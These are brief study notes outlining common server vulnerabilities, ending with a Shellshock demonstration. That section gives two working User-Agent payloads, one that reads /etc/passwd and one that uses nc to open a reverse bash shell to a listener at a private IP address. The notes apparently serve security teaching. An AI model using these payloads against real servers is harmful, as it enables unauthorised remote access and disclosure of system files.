Common Vulnerabilities Pt.1
---------------------------

- Servers/Endpoints

-   Missing Patches
-   Unsupported OS and/or Apps
-   Buffer Overflows
-   Priv Esc
-   Arbitrary Code Execution
    -   Remote Code Execution
        -   Shellshock Demo
            -   In "User Agent" field
            -   Test for Shellshock
                -   `() { :;}; echo $(</etc/passwd)`
            -   Start listener
            -   `() { :;}; /usr/bin/nc -nv 192.168.55.196 9999 -e /bin/bash`